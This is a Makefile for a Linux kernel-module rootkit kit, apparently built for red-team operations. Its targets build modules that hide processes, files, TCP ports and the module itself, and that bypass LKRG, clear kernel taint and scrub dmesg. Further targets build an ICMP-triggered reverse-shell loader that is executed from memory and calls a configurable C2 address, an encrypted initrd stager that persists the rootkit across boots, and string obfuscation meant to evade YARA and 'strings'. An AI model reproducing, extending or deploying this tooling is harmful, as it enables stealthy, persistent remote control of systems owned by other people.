# config.mk — per-target build configuration
NCH_DIR := $(abspath $(dir $(lastword $(MAKEFILE_LIST))))
# kbuild changes cwd and overrides CURDIR when it re-enters via `make -C`,
# so anchor the tree in a variable that also works from the sub-make (M=).
-include $(NCH_DIR)/config.mk

# Defaults (overridden by config.mk)
C2_IP ?= 127.0.0.1
C2_PORT ?= 443
ICMP_MAGIC_SEQ ?= 1337
ICMP_MAGIC_PAYLOAD ?= SINGTRIG
MODULE_NAME ?= net_core_helper
CRON_TAG ?= SYS_CACHE_INIT


# ICMP_MAGIC_SEQ is legacy and has no runtime consumer.
# Derived
KO = $(MODULE_NAME).ko
RELEASE_DIR = $(NCH_DIR)/dist
STAGER_SRC = $(NCH_DIR)/persist/stager.c
CHACHA_SRC = $(NCH_DIR)/loader/chacha20.c
CHACHA_TOOL_SRC = $(NCH_DIR)/loader/chacha_tool.c
LOADER_SRC = $(NCH_DIR)/loader/loader.c $(NCH_DIR)/loader/hmac_sha256.c
BLOB_KEY_FILE = $(NCH_DIR)/.blob_key

# Kernel module build
obj-m += $(MODULE_NAME).o




# TARGET_KVER: build for a different kernel version (cross-kernel build)
# Usage: make release TARGET_KVER=6.8.0-147-generic KDIR=/path/to/headers
# Or:   make release TARGET_KVER=6.8.0-147-generic (uses /lib/modules/$(TARGET_KVER)/build)
TARGET_KVER ?= $(shell uname -r)
export TARGET_KVER
KDIR ?= /lib/modules/$(TARGET_KVER)/build
# BTF source for `make btf`: the target kernel's own BTF. When the build host
# runs a different kernel (or has only headers), mirror the guest's file here.
VMLINUX_BTF ?= /sys/kernel/btf/vmlinux

# Hook backend: >=4.17 uses ftrace IPMODIFY; <4.17 (3.10 RHEL7 / 4.4
# Photon) uses the kprobe backend — no __x64_sys_* wrappers exist there.
# Parse TARGET_KVER major.minor: if major<4 OR (major==4 AND minor<17)
# link kprobe_helper.o instead of ftrace_helper.o.
NCH_KVER_MAJOR := $(word 1,$(subst ., ,$(TARGET_KVER)))
NCH_KVER_MINOR := $(word 2,$(subst ., ,$(TARGET_KVER)))
NCH_USE_KPROBE := $(shell [ "$(NCH_KVER_MAJOR)" -lt 4 ] || { [ "$(NCH_KVER_MAJOR)" -eq 4 ] && [ "$(NCH_KVER_MINOR)" -lt 17 ]; } && echo 1)
ifeq ($(NCH_USE_KPROBE),1)
NCH_HOOK_OBJ := ftrace/kprobe_helper.o
else
NCH_HOOK_OBJ := ftrace/ftrace_helper.o
endif

# Stage-1 chainload seed: built on >=4.17 only.  The initrd stager loads the
# seed (encrypted as blob.bin); the seed kthread loads the real module from
# anonymous shmem via the kernel's static loader.  <4.17 keeps the direct
# stage-2 blob path (no ftrace backend for the seed's module_load hook).
SEED_DIR = $(NCH_DIR)/seed
SEED_KO = $(SEED_DIR)/net_seed_helper.ko
SEED_DIST_KO = $(RELEASE_DIR)/net_seed_helper.ko
SEED_BLOB_BIN = $(SEED_DIR)/seed_blob.bin
SEED_KEY_HDR = $(SEED_DIR)/seed_blob_key.h
SEED_BLOB_S = $(SEED_DIR)/seed_blob.S
ifeq ($(NCH_USE_KPROBE),1)
NCH_SEED_ENABLE := 0
BLOB_INPUT = $(KO)
else
NCH_SEED_ENABLE := 1
BLOB_INPUT = $(SEED_DIST_KO)
endif
# 5.4 Ubuntu exports only some retpoline thunks; a seed built with the full
# thunk set can reference __x86_indirect_thunk_r8 and fail insmod with
# "Unknown symbol in module".  Keep direct indirect branches for that one
# target; >=5.10 modules use the exported thunk set.
NCH_KVER_LT510 := $(shell [ "$(NCH_KVER_MAJOR)" -lt 5 ] || { [ "$(NCH_KVER_MAJOR)" -eq 5 ] && [ "$(NCH_KVER_MINOR)" -lt 10 ]; } && echo 1)
ifeq ($(NCH_KVER_LT510),1)
SEED_EXTRA_CFLAGS := -mindirect-branch=keep
else
SEED_EXTRA_CFLAGS :=
endif

$(MODULE_NAME)-objs := main.o \
    modules/reset_tainted.o \
    modules/boot_camouflage.o \
    modules/hiding_directory.o \
    modules/hiding_tcp.o \
    modules/clear_taint_dmesg.o \
    modules/hidden_pids.o \
    modules/hiding_stat.o \
    modules/hooks_write.o \
    modules/hiding_chdir.o \
    modules/hiding_readlink.o \
    modules/hiding_maps.o \
    modules/open.o \
    modules/bpf_hook.o \
    modules/icmp.o \
    modules/icmp_chacha.o \
    modules/task.o \
    modules/audit.o \
    modules/lkrg_bypass.o \
    modules/sysrq_hook.o \
    modules/pid_probes.o \
    modules/selfdefense.o \
    modules/hide_module.o modules/trace.o $(NCH_HOOK_OBJ) \
    modules/mod_tree_hide.o \
    modules/mem_hide.o \
    modules/hidden_patterns.o \
    modules/hidden_inodes.o \
    modules/hiding_notify.o \
    modules/beacon.o

# Bake trigger secret into the module via generated header (robust against
# make/gcc quote-stripping through the kernel sub-make).
# isolation switches (-DFOO=1) — make variables do NOT become -D by themselves
DEFS = $(foreach s,MTREE_OFF MEMHIDE_OFF SELFDEF_OFF CTD_OFF CORE_MIN LKRG_OFF HIDSTAT_OFF HIDTCP_OFF,$(if $($(s)),-D$(s)=1))
# Beacon config: bake interval/jitter into module
DEFS += -DBEACON_ENABLED=$(BEACON_ENABLED) \
        -DBEACON_INTERVAL=$(BEACON_INTERVAL) \
        -DBEACON_JITTER=$(BEACON_JITTER) \
        -DBEACON_STARTUP_JITTER=$(BEACON_STARTUP_JITTER) \
        -DBEACON_MAX_BACKOFF=$(BEACON_MAX_BACKOFF) \
        -DC2_PORT_RANGE=$(C2_PORT_RANGE)
# Derive unlock path from TRIGGER_SECRET: sha256(secret+"ul")[:8].
# Unknown to blue team without the secret; stable across builds with same secret.
NCH_UNLOCK_HASH := $(shell python3 -c \
    "import hashlib; \
     s='$(TRIGGER_SECRET)'.encode()[:32]; \
     print(hashlib.sha256(s+b'ul').hexdigest()[:8])" 2>/dev/null || echo "00000000")
# NCH_UNLOCK_HASH is written into trigger_secret.h as a proper C string (not -D)
# to avoid Kbuild quoting issues with ccflags-y string literals.
# Session key for the loader's PTY relay: TRIGGER_SECRET padded/truncated to
# 32 bytes, XOR-encoded so the secret is not a string literal in the binary.
NCH_SESS_KEY_ENC := $(shell python3 -c \
    "s=('$(TRIGGER_SECRET)'+'0'*32)[:32]; \
     print('{'+','.join(str(ord(c)^0x5A) for c in s)+'}')" 2>/dev/null || echo '{0}')
# F5: XOR-encode C2 IP — prevents IP from appearing in `strings dist/loader`.
# Key derived from first byte of TRIGGER_SECRET so it varies per deploy.
NCH_C2_XOR := $(shell python3 -c "print(ord('$(TRIGGER_SECRET)'[0]) & 0xFF)" 2>/dev/null || echo 42)
NCH_C2_IP_ENC := $(shell python3 -c \
    "k=$(NCH_C2_XOR); ip='$(C2_IP)'; print('{'+','.join(str(ord(c)^k) for c in ip)+',0}')" \
    2>/dev/null || echo '{0}')
# Length of C2_IP: the XOR encoding is not NUL-safe (a zero byte appears
# whenever ip[0] == TRIGGER_SECRET[0]), so decode by length, not sentinel.
NCH_C2_IP_LEN := $(shell python3 -c "print(len('$(C2_IP)'))" 2>/dev/null || echo 9)
DEFS += -DNCH_C2_XOR=$(NCH_C2_XOR) -DNCH_C2_IP_ENC='$(NCH_C2_IP_ENC)' -DNCH_C2_IP_LEN=$(NCH_C2_IP_LEN)
# F12: Derive ICMP magic ID from TRIGGER_SECRET: sha256(secret+"id")[:2] as uint16.
# Used as the ICMP echo id field — replaces the fingerprintable seq range.
NCH_ICMP_ID := $(shell python3 -c \
    "import hashlib; s='$(TRIGGER_SECRET)'.encode()[:32]; \
     print(int(hashlib.sha256(s+b'id').hexdigest()[:4],16))" \
    2>/dev/null || echo 1337)
DEFS += -DNCH_ICMP_ID=$(NCH_ICMP_ID)
KMOD_CFLAGS = -DTRIGGER_SECRET_LEN=$(TRIGGER_SECRET_LEN) -DPORT=$(C2_PORT) -DHIDDEN_PORT=$(C2_PORT) $(DEFS)
# Probe whether struct module uses core_layout (upstream >=4.5 and Ubuntu 4.4.x backport)
# vs the older module_core/core_size fields (vanilla 3.10, CentOS 7).
# Debian split headers put struct module in the sibling *-common tree.
_MODULE_H := $(wildcard $(KDIR)/include/linux/module.h) \
    $(wildcard $(KDIR)/../linux-headers-*-common/include/linux/module.h)
_HAVE_CORE_LAYOUT := $(shell grep -qs 'core_layout' $(_MODULE_H) 2>/dev/null && echo 1)
ifeq ($(_HAVE_CORE_LAYOUT),1)
KMOD_CFLAGS += -DNCH_HAVE_CORE_LAYOUT=1
endif
# Probe for mtn_core in struct module (Ubuntu 4.4.302 ABI with latch-tree nodes directly on mod).
_HAVE_MTN_CORE := $(shell grep -qs 'mtn_core' $(_MODULE_H) 2>/dev/null && echo 1)
ifeq ($(_HAVE_MTN_CORE),1)
KMOD_CFLAGS += -DNCH_HAVE_MTN_CORE=1
endif
# -fno-omit-frame-pointer: required on kernels with CONFIG_FRAME_POINTER=y
# (Ubuntu 20.04 5.4, Fedora 32-33). Objtool treats frame-pointer violations
# as hard errors on those kernels — the build fails without this flag.
# No-op on kernels with CONFIG_ORC_UNWINDER (5.10+, most Debian/Ubuntu).
KMOD_CFLAGS += -fno-omit-frame-pointer
# <4.17 kprobe backend: unconverted ftrace-style hook bodies are dead
# code (tables gated empty, P6) — -Wunused-function would -Werror them.
ifeq ($(NCH_USE_KPROBE),1)
KMOD_CFLAGS += -Wno-unused-function -Wno-unused-variable
endif
TRIGGER_HDR = $(NCH_DIR)/include/trigger_secret.h
LOADER_BLOB_HDR = $(NCH_DIR)/include/loader_blob.h


# depend on config.mk so editing the secret/IP/seq always regenerates it
$(TRIGGER_HDR): $(wildcard $(NCH_DIR)/config.mk)
	@python3 -c "\
key=0x5A; s='$(TRIGGER_SECRET)'; \
enc=','.join('0x%02x'%(b^key) for b in s.encode()); \
print('#ifdef NCH_NEED_TRIGGER'); \
print('#define NCH_TRIGGER_XOR_KEY 0x5A'); \
print('static unsigned char _enc_trigger_secret[]={'+enc+',0x00};'); \
print('static inline void nch_decode_trigger(char *dst,int len){'); \
print('  int i;for(i=0;i<len;i++)dst[i]=_enc_trigger_secret[i]^NCH_TRIGGER_XOR_KEY;'); \
print('  dst[len]=0;}'); \
print('#endif'); \
" > $@
	@printf '#define ICMP_MAGIC_SEQ %s\n' "$(ICMP_MAGIC_SEQ)" >> $@
	@printf '#define NCH_ICMP_ID %s\n' "$(NCH_ICMP_ID)" >> $@
	@printf '#define NCH_UNLOCK_HASH_ENC {' >> $@
	@python3 -c "h='$(NCH_UNLOCK_HASH)'; print(','.join('0x%02x'%(ord(c)^0x5A) for c in h))" | tr -d '\n' >> $@
	@printf '}\n#define NCH_UNLOCK_HASH_LEN 8\n' >> $@
	@# v8.5 (critic T3): plaintext magic bytes hit `strings`/YARA directly.
	@# Store XOR'd with the same rotating key as the secret; decode at init.
	@printf '#define ICMP_MAGIC_PAYLOAD_ENC {' >> $@
	@python3 -c "print(','.join('0x%02x' % (b ^ 0x5A) for b in b'$(ICMP_MAGIC_PAYLOAD)'))" | tr -d '\n' >> $@
	@printf '}\n#define ICMP_MAGIC_PAYLOAD_LEN %s\n' "$$(python3 -c "print(len(b'$(ICMP_MAGIC_PAYLOAD)'))")" >> $@

# Warn loudly when shipping dev defaults (critic F12.1)
# Hard-fail on the public dev secret (critic: warn-only is not enough).
# Escape hatch for local testing: RELEASE_ALLOW_DEFAULT=1.
release-precheck: check-config $(TRIGGER_HDR)
	@python3 $(NCH_DIR)/scripts/syscall_surface.py --headers $(KDIR) --src $(NCH_DIR) --soft
	@if [ "$(TRIGGER_SECRET)" = "singtrig-dev-secret-32-bytes-ok!" ]; then \
		if [ "$(RELEASE_ALLOW_DEFAULT)" = "1" ]; then \
			echo "[precheck] TRIGGER_SECRET = public default (allowed)"; \
		else \
			echo "!! ERROR: TRIGGER_SECRET is the public dev default."; \
			echo "   Set a random secret in config.mk, or pass RELEASE_ALLOW_DEFAULT=1"; \
			exit 1; \
		fi; \
	fi
	@# ICMP_MAGIC_SEQ has no runtime consumer (the trigger randomizes seq);
	@# no precheck on it — a dead default must not block a real release.
	@if [ "$(ICMP_MAGIC_PAYLOAD)" = "SINGTRIG" ]; then \
		if [ "$(RELEASE_ALLOW_DEFAULT)" = "1" ]; then \
			echo "[precheck] ICMP_MAGIC_PAYLOAD = public default (allowed)"; \
		else \
			echo "!! ERROR: ICMP_MAGIC_PAYLOAD is the public default."; \
			echo "   Set a random magic in config.mk, or pass RELEASE_ALLOW_DEFAULT=1"; \
			exit 1; \
		fi; \
	fi
	@if [ "$$(printf '%s' "$(TRIGGER_SECRET)" | wc -c)" -ne 32 ]; then \
		echo "!! ERROR: TRIGGER_SECRET must be exactly 32 bytes (trigger.py and the session key require 32)"; \
		exit 1; \
	fi
	@case "$(TRIGGER_SECRET)" in \
		*[\'\"\`\$$\;\&\|\\\ ]*) \
			echo "!! ERROR: TRIGGER_SECRET contains shell-hostile characters"; \
			exit 1;; \
	esac
	@if [ "$(TRIGGER_SECRET_LEN)" != "32" ]; then \
		echo "!! ERROR: TRIGGER_SECRET_LEN must be 32"; \
		exit 1; \
	fi
	@if [ -z "$(MODULE_NAME)" ] || printf '%s' "$(MODULE_NAME)" | grep -qi 'singular'; then \
		echo "!! ERROR: MODULE_NAME must not identify the kit"; \
		exit 1; \
	fi
	@if ! printf '%s' "$(C2_PORT)" | grep -qE '^[0-9]+$$' || [ "$(C2_PORT)" -lt 1 ] || [ "$(C2_PORT)" -gt 65535 ]; then \
		echo "!! ERROR: C2_PORT must be 1-65535"; \
		exit 1; \
	fi
	@if [ -z "$(C2_IP)" ]; then \
		echo "!! ERROR: C2_IP is empty"; \
		exit 1; \
	fi
	@if [ $$(printf '%s' "$(ICMP_MAGIC_PAYLOAD)" | wc -c) -ne 8 ]; then \
		echo "!! ERROR: ICMP_MAGIC_PAYLOAD must be exactly 8 bytes"; \
		exit 1; \
	fi
	@if [ "$(C2_IP)" = "127.0.0.1" ]; then \
		if [ "$(RELEASE_ALLOW_DEFAULT)" = "1" ]; then \
			echo "[precheck] C2_IP = 127.0.0.1 (allowed)"; \
		else \
			echo "!! ERROR: C2_IP is 127.0.0.1 — set a real C2 address."; \
			echo "   Local lab builds: pass RELEASE_ALLOW_DEFAULT=1"; \
			exit 1; \
		fi; \
	fi

# Loader embedded as byte array: the module execs it from a memfd,
# so no loader file ever touches the rootfs. Built BEFORE the module.
$(LOADER_BLOB_HDR): $(RELEASE_DIR)/loader
	@python3 -c "import sys; d=open('$(RELEASE_DIR)/loader','rb').read(); \
		open('$(LOADER_BLOB_HDR)','w').write( \
		'static const unsigned char loader_blob[] = {' + \
		','.join('0x%02x'%b for b in d) + '};\\n' + \
		'static const unsigned int loader_blob_len = %d;\\n' % len(d))"

# kbuild re-enters this Makefile with KERNELRELEASE set; there the kernel
# targets are `modules`/`clean`, so `all` must not shell out to kbuild again
# (that recursion never terminates).
# When kbuild includes this Makefile (KERNELRELEASE set) only obj-m/-objs
# matter; Makefile.build owns `all`/`clean` there. Setting a default goal or a
# competing `all` in that context makes the build recurse forever.
ifeq ($(KERNELRELEASE),)

# `all` must stay the default goal: the generated header target would otherwise
# become the default and a bare `make` would only rewrite the header and exit 0
# without compiling (that breaks setup.sh / load_and_persistence.sh).
.DEFAULT_GOAL := all

# Fresh clone: fail with a helpful hint instead of make's missing-prerequisite
# error (config.mk is per-target and untracked).
.PHONY: check-config
check-config:
	@if [ ! -f $(NCH_DIR)/config.mk ]; then \
		echo "!! ERROR: config.mk missing — run 'make setup' (it generates one) or cp config.mk.example config.mk and set TRIGGER_SECRET"; \
		exit 1; \
	fi

# The .ko is compiled with DWARF but kbuild emits .BTF only when a `vmlinux`
# file exists in objtree, and distro headers do not ship one. Without .BTF the
# kernel never registers /sys/kernel/btf/<module>, so nch_hidden_btf_id stays
# 0 and bpf_hook has nothing to hide - the module silently lacked the
# protection it appeared to have. `make btf` fills it in from the target's own
# BTF (VMLINUX_BTF defaults to /sys/kernel/btf/vmlinux).
.PHONY: btf
btf:
	@if readelf -S $(KO) 2>/dev/null | grep -q '\.BTF'; then \
		echo "[btf] $(KO) already carries .BTF"; \
	elif [ ! -f "$(VMLINUX_BTF)" ]; then \
		echo "[btf] $(VMLINUX_BTF) missing - generate the .ko on a host of the same kernel"; \
		exit 1; \
	else \
		PATH="$(NCH_DIR)/scripts/bin:$$PATH" pahole -J --btf_base "$(VMLINUX_BTF)" \
			--lang_exclude=rust --btf_gen_floats --btf_gen_optimized \
			--skip_encoding_btf_inconsistent_proto $(KO) && echo "[btf] added to $(KO)"; \
	fi

all: check-config $(TRIGGER_HDR) $(RELEASE_DIR)/loader $(LOADER_BLOB_HDR)
	+$(MAKE) -C $(KDIR) M=$(NCH_DIR) modules ccflags-y="$(KMOD_CFLAGS)"

clean:
	+$(MAKE) -C $(KDIR) M=$(NCH_DIR) clean
	-@[ -f $(SEED_DIR)/Makefile ] && $(MAKE) -C $(SEED_DIR) KDIR=$(KDIR) clean >/dev/null 2>&1 || true
	rm -rf $(RELEASE_DIR)
	rm -f $(TRIGGER_HDR) $(LOADER_BLOB_HDR)
	rm -f $(SEED_BLOB_BIN) $(SEED_KEY_HDR) $(SEED_BLOB_S) $(SEED_KO) $(SEED_DIST_KO)

# Cross-kernel release: build + package for a specific kernel
# Usage: make release-kver TARGET_KVER=6.8.0-147-generic
# clean first, in its own sub-make: as a sibling prerequisite of the trigger
# header it would delete the header after make already decided it was up to
# date (parallel/ordered prerequisite race).
release-kver:
	+$(MAKE) release-precheck
	+$(MAKE) clean
	+$(MAKE) _release-kver

_release-kver: release-precheck $(TRIGGER_HDR) $(RELEASE_DIR)/loader $(LOADER_BLOB_HDR)
	+$(MAKE) -C $(KDIR) M=$(NCH_DIR) modules ccflags-y="$(KMOD_CFLAGS)"
	$(MAKE) release-strip
	+$(MAKE) release-artifacts

release-strip:
	@if [ -f $(KO) ]; then \
		strip --strip-unneeded $(KO) 2>/dev/null || strip --strip-debug $(KO); \
		python3 $(NCH_DIR)/scripts/scrub_paths.py $(KO) $(NCH_DIR); \
		objcopy --remove-section=.comment $(KO) 2>/dev/null || true; \
	fi

# ---- Stage-1 chainload seed (>=4.17) ----------------------------------
# seed_blob.bin is the stripped stage-2 module XOR-obfuscated with a fresh
# per-build 32-byte key (split A/B, reconstructed at run time).  It is linked
# into the seed as a raw .rodata object; the initrd blob encrypts the seed.
.PHONY: seed-blob seed
release-strip: $(KO)
seed-blob: release-strip
	@python3 $(NCH_DIR)/scripts/gen_seed_blob.py $(KO) $(SEED_BLOB_BIN) $(SEED_KEY_HDR) $(SEED_BLOB_S)

ifeq ($(NCH_SEED_ENABLE),1)
seed: seed-blob
	+$(MAKE) -C $(SEED_DIR) KDIR=$(KDIR) STAGE2_NAME=$(MODULE_NAME) SEED_EXTRA_CFLAGS="$(SEED_EXTRA_CFLAGS)" all
	@strip --strip-debug $(SEED_KO) 2>/dev/null || true
	@python3 $(NCH_DIR)/scripts/scrub_paths.py $(SEED_KO) $(NCH_DIR) || true
	@objcopy --remove-section=.comment --remove-section=.BTF --remove-section=.BTF.base $(SEED_KO) 2>/dev/null || true

$(SEED_DIST_KO): seed | $(RELEASE_DIR)
	@cp $(SEED_KO) $@
else
seed:
	@echo "[seed] skipped (<4.17: no ftrace backend for module_load hook)"
endif

# Serialize the prerequisites: blob.bin encrypts the stripped module, so
# strip and encrypt must never run concurrently under `make -j` (a parallel
# release could ship a partially stripped/encrypted blob).
.NOTPARALLEL: release-artifacts

release-artifacts: release-precheck release-strip $(RELEASE_DIR)/stager $(RELEASE_DIR)/chacha_tool $(RELEASE_DIR)/loader $(RELEASE_DIR)/blob.bin
	@cp $(NCH_DIR)/server/c2_session.py $(RELEASE_DIR)/c2_session.py
	@echo ""
	@echo "=== RELEASE for kernel $(TARGET_KVER) ==="
	@echo "Module:  $(MODULE_NAME).ko"
	@echo "Blob:    dist/blob.bin"
	@echo "Stager:  dist/stager"
	@echo "Loader:  dist/loader (C2: $(C2_IP):$(C2_PORT))"

# ---- Syscall-surface audit (root-cause ratchet) ----
# Class-completeness gate: every path-taking syscall in the target's x64/ia32
# tables must be hooked or exempted in scripts/syscall_surface.py. Fixing
# instances one at a time made the review loop oscillate.
audit:
	python3 $(NCH_DIR)/scripts/syscall_surface.py --headers $(KDIR) --src $(NCH_DIR)
	python3 $(NCH_DIR)/scripts/static_ratchet.py
	python3 $(NCH_DIR)/scripts/surface_map.py
	python3 $(NCH_DIR)/scripts/ship_gate.py

# ---- Tests: raw-ABI probe (ia32 int 0x80 + getdents) ----
# -no-pie: int 0x80 truncates pointers to 32 bits; a PIE load address
# above 4 GB would make every ia32 probe return -EFAULT.
test/sysprobe: test/sysprobe.c
	$(CC) -O2 -static -no-pie -o $@ $< 2>/dev/null || $(CC) -O2 -static -o $@ $<
	strip $@ 2>/dev/null || true

# ---- Utilities ----
$(RELEASE_DIR):
	mkdir -p $(RELEASE_DIR)

# ---- Blob encryption key (generated once per release, shared by stager + blob) ----
$(BLOB_KEY_FILE): | $(RELEASE_DIR)
	@python3 -c "import os; print(os.urandom(32).hex())" > $@

# ---- Stager: generic blob loader (key baked in at compile time) ----
# The key is never embedded as one 32-byte literal: A = key ^ mask, B = mask
# (fresh random mask per build), reconstructed into a stack buffer at run
# time and zeroed after use. Both halves alone reveal nothing about the key.
$(RELEASE_DIR)/stager: $(STAGER_SRC) $(CHACHA_SRC) $(BLOB_KEY_FILE) | $(RELEASE_DIR)
	@KEY_DEFS=$$(python3 -c "import os; h=bytes.fromhex(open('$(BLOB_KEY_FILE)').read().strip()); m=os.urandom(32); a=bytes(x^y for x,y in zip(h,m)); print('-DBLOB_KEY_A={'+','.join('0x%02x'%b for b in a)+'} -DBLOB_KEY_B={'+','.join('0x%02x'%b for b in m)+'}')"); \
	gcc -std=c99 -Os $(_STAGER_STATIC) $$KEY_DEFS -o $@ $(STAGER_SRC) $(CHACHA_SRC)
	strip --strip-all $@
	objcopy --remove-section=.comment $@ 2>/dev/null || true

# ---- ChaCha tool: encrypt/decrypt ----
$(RELEASE_DIR)/chacha_tool: $(CHACHA_TOOL_SRC) $(CHACHA_SRC) | $(RELEASE_DIR)
	gcc -std=c99 -O2 -o $@ $(CHACHA_TOOL_SRC) $(CHACHA_SRC)
	strip $@
	objcopy --remove-section=.comment $@ 2>/dev/null || true

# ---- Loader: revshell PTY agent ----
# -static below 6.x: a dynamic loader cross-built on 24.04 hard-requires
# GLIBC_2.34, which <=20.04 targets (5.4/5.10 cells, glibc 2.31) cannot
# satisfy — the exec fails with "version GLIBC_2.34 not found" and the C2
# shell never starts. 3.x/4.0-4.16 additionally need it for TCG startup
# speed. Static linking uses the same _LUTIL probe as the stager.
_KVER_MAJ := $(word 1,$(subst ., ,$(TARGET_KVER)))
_KVER_MIN := $(word 2,$(subst ., ,$(TARGET_KVER)))
# The loader is ALWAYS static. The build host's glibc is newer than a target's
# (e.g. Debian 13/glibc 2.36 building for Ubuntu 5.4/glibc 2.31): a dynamic
# loader then fails at exec with "GLIBC_2.34 not found" and the C2 shell never
# starts (measured on the 5.4 guest). Version-gating on the *host* kernel was
# the bug — the target is what matters, and a static loader runs everywhere.
_LOADER_STATIC := -static
# The stager ALWAYS runs from the initramfs (scripts/local-bottom/59-blk-*,
# before pivot_root), and an initrd carries no /lib64/ld-linux and no libc.
# A dynamic stager therefore cannot exec there at all: on 6.8 the module
# simply never loaded at boot while the installer still printed DEPLOYED
# (measured on VM 112 — the initrd held the right entries, the ORDER listed
# the hook, and the hook ran; the exec failed). Static on every kernel.
_STAGER_STATIC := -static
# -lutil: required for openpty() on glibc < 2.33 and static builds; glibc
# >= 2.33 (Debian 12+, Ubuntu 24.04+) absorbed openpty into libc and removed
# libutil.so. Auto-detect at build time so the same Makefile works everywhere.
# Check libutil: needed for openpty on glibc < 2.33 (Debian 11 glibc 2.31 has it)
_LUTIL := $(shell $(CC) -lutil -shared -o /dev/null -x c /dev/null 2>/dev/null && echo "-lutil" || echo "")
# Fallback: if probe fails but openpty is in libutil, use it anyway on <2.33
ifeq ($(_LUTIL),)
_LUTIL := $(shell echo "void openpty(){}"|$(CC) -shared -o /dev/null -x c - -lutil 2>/dev/null && echo "-lutil" || echo "")
endif
.PHONY: loader
loader: $(RELEASE_DIR)/loader $(LOADER_BLOB_HDR)

$(RELEASE_DIR)/loader: $(LOADER_SRC) $(CHACHA_SRC) $(wildcard $(NCH_DIR)/config.mk) | $(RELEASE_DIR)
	gcc -std=c99 -Os $(_LOADER_STATIC) -DNCH_C2_XOR=$(NCH_C2_XOR) -DNCH_C2_IP_ENC='$(NCH_C2_IP_ENC)' -DNCH_C2_IP_LEN=$(NCH_C2_IP_LEN) -DNCH_SESS_KEY_ENC='$(NCH_SESS_KEY_ENC)' -DNCH_SESS_KEY_LEN=$(TRIGGER_SECRET_LEN) -DC2_PORT=$(C2_PORT) -o $@ $(LOADER_SRC) $(CHACHA_SRC) $(_LUTIL)
	strip $@
	objcopy --remove-section=.comment $@ 2>/dev/null || true

# ---- Encrypted blob from .ko (key-separated: nonce+ct only) ----
$(RELEASE_DIR)/blob.bin: $(BLOB_INPUT) $(RELEASE_DIR)/chacha_tool $(BLOB_KEY_FILE) | $(RELEASE_DIR)
	$(RELEASE_DIR)/chacha_tool enc $$(cat $(BLOB_KEY_FILE)) < $(BLOB_INPUT) > $@

# ---- Release: all artifacts in one command ----
release:
	+$(MAKE) release-precheck ICMP_MAGIC_SEQ=$(ICMP_MAGIC_SEQ)
	+$(MAKE) clean
	+$(MAKE) all ICMP_MAGIC_SEQ=$(ICMP_MAGIC_SEQ)
	@# release-strip drops debug/unneeded locals, scrubs the absolute build
	@# path, the compiler identification and the source paths embedded by
	@# WARN sites, and removes .comment. The dmesg and kallsyms filters match
	@# the names the kernel reports at runtime (module name, freed
	@# .init/.exit symbols), not our stripped locals — strip --strip-unneeded
	@# removes local symbols such as nch_init, so the name-prefix guard in
	@# selfdefense.c only fires on builds whose locals survive.
	$(MAKE) release-strip
	$(MAKE) release-artifacts ICMP_MAGIC_SEQ=$(ICMP_MAGIC_SEQ)
	@echo ""
	@echo "=== RELEASE BUILD COMPLETE ==="
	@echo "Module:  $(KO)"
	@echo "Blob:    dist/blob.bin (encrypted)"
	@echo "Stager:  dist/stager"
	@echo "Loader:  dist/loader (C2: $(C2_IP):$(C2_PORT))"
	@echo ""
	@echo "Deploy:  bash persist/install.sh"
	@echo "Remove:  bash persist/uninstall.sh"


# ---- Test: E2E validation (run on target; needs root for raw ICMP) ----
test:
	sudo -n bash test/e2e_test.sh

endif # !KERNELRELEASE

.PHONY: all clean release release-kver release-artifacts release-precheck release-strip _release-kver test seed seed-blob
